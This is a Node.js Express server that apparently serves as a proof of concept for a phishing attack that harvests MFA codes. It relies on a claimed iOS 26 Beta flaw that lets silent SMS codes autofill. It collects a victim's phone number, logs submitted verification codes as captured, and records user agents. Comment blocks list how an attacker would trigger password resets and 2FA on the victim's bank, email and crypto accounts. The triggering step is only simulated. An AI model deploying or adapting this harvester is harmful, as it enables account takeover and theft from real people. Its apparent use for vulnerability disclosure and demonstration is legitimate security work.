const express = require('express');
const bodyParser = require('body-parser');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

// Set up logging directory for Docker compatibility
const LOG_DIR = path.join(__dirname, '../logs');
const LOG_FILE = path.join(LOG_DIR, 'challenge_log.txt');

// Ensure logs directory exists
if (!fs.existsSync(LOG_DIR)) {
    fs.mkdirSync(LOG_DIR, { recursive: true });
}

// Serve device_check.html as the entry point
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, '../public/device_check.html'));
});

// Middleware
app.use(bodyParser.json());
app.use(express.static(path.join(__dirname, '../public'))); // Serve static files from public directory



// Ensure log file exists
if (!fs.existsSync(LOG_FILE)) {
    fs.writeFileSync(LOG_FILE, '--- Challenge Log ---\n', 'utf8');
}

// API Routes
app.post('/api/start-challenge', async (req, res) => {
    try {
        const { phoneNumber } = req.body;
        
        if (!phoneNumber) {
            return res.status(400).json({ message: 'Phone number is required' });
        }
        // Log the challenge start
        const logEntry = `Challenge started: ${phoneNumber} [${new Date().toISOString()}]\n`;
        fs.appendFileSync(LOG_FILE, logEntry, 'utf8');
        
        // ============================================================================
        // MALICIOUS ACTOR INTEGRATION POINT
        // ============================================================================
        // This is where a malicious actor would initiate an MFA request to a 
        // legitimate service (e.g., banking app, social media, email provider) 
        // using the victim's phone number.
        //
        // Example malicious actions:
        // 1. Initiate password reset on victim's bank account
        // 2. Attempt login to victim's social media accounts
        // 3. Request MFA code from victim's email provider
        // 4. Trigger 2FA on victim's cryptocurrency exchange
        //
        // The legitimate service will then send an SMS with an MFA code to the 
        // victim's phone. Due to iOS 26 Beta behavior, this SMS will not show 
        // a push notification if it comes from an unknown sender, but the code 
        // will still be available for autofill.
        //
        // Implementation examples:
        // - HTTP requests to legitimate service APIs
        // - Automated browser sessions using tools like Puppeteer
        // - Direct integration with service SDKs
        // - Social engineering calls to customer service
        //
        // The malicious actor would replace this comment block with actual code
        // to trigger MFA requests on the victim's legitimate accounts.
        // ============================================================================
        
        console.log(`Simulated MFA request initiated for ${phoneNumber}`);
        console.log(`In a real attack, this would trigger an MFA request to the victim's device`);
        
        return res.status(200).json({ message: 'Verification code sent' });
    } catch (error) {
        console.error('Error starting challenge:', error);
        return res.status(500).json({ message: 'Server error' });
    }
});

app.post('/api/verify-code', (req, res) => {
    try {
        const { phoneNumber, verificationCode } = req.body;
        
        if (!phoneNumber || !verificationCode) {
            return res.status(400).json({ message: 'Phone number and verification code are required' });
        }
        
        // ============================================================================
        // MALICIOUS CODE HARVESTING POINT
        // ============================================================================
        // At this point, the malicious app has successfully obtained an MFA code
        // that was intended for a legitimate service. The code was either:
        // 1. Autofilled from a silent SMS (iOS 26 Beta vulnerability)
        // 2. Manually entered by the victim who didn't realize the SMS was 
        //    for a different service
        //
        // A real malicious actor would now:
        // 1. Immediately use this code to authenticate with the legitimate service
        // 2. Complete the account takeover or unauthorized transaction
        // 3. Potentially trigger additional MFA requests for other services
        // ============================================================================
        
        // Log the captured MFA code (in real attack, this would be used maliciously)
        const logEntry = `MFA CODE CAPTURED: ${phoneNumber} ${verificationCode} [${new Date().toISOString()}]\n`;
        fs.appendFileSync(LOG_FILE, logEntry, 'utf8');
        
        console.log(`CAPTURED MFA CODE: ${verificationCode} for ${phoneNumber}`);
        console.log(`In a real attack, this code would be used to take control of a victim's account(s)`);
        
        return res.status(200).json({ message: 'Verification successful' });
    } catch (error) {
        console.error('Error verifying code:', error);
        return res.status(500).json({ message: 'Server error' });
    }
});

// API endpoint for logging user agents from device compatibility check
app.post('/api/log-user-agent', (req, res) => {
    try {
        const { userAgent } = req.body;
        
        if (!userAgent) {
            return res.status(400).json({ message: 'User agent is required' });
        }
        
        // Log the user agent for analysis
        const logEntry = `User Agent: ${userAgent} [${new Date().toISOString()}]\n`;
        fs.appendFileSync(LOG_FILE, logEntry, 'utf8');
        
        console.log(`User agent logged: ${userAgent}`);
        
        return res.status(200).json({ message: 'User agent logged successfully' });
    } catch (error) {
        console.error('Error logging user agent:', error);
        return res.status(500).json({ message: 'Server error' });
    }
});

// Start the server
app.listen(PORT, '0.0.0.0', () => {
    console.log(`Server running on port ${PORT}`);
    console.log(`Access locally via: http://localhost:${PORT}`);
});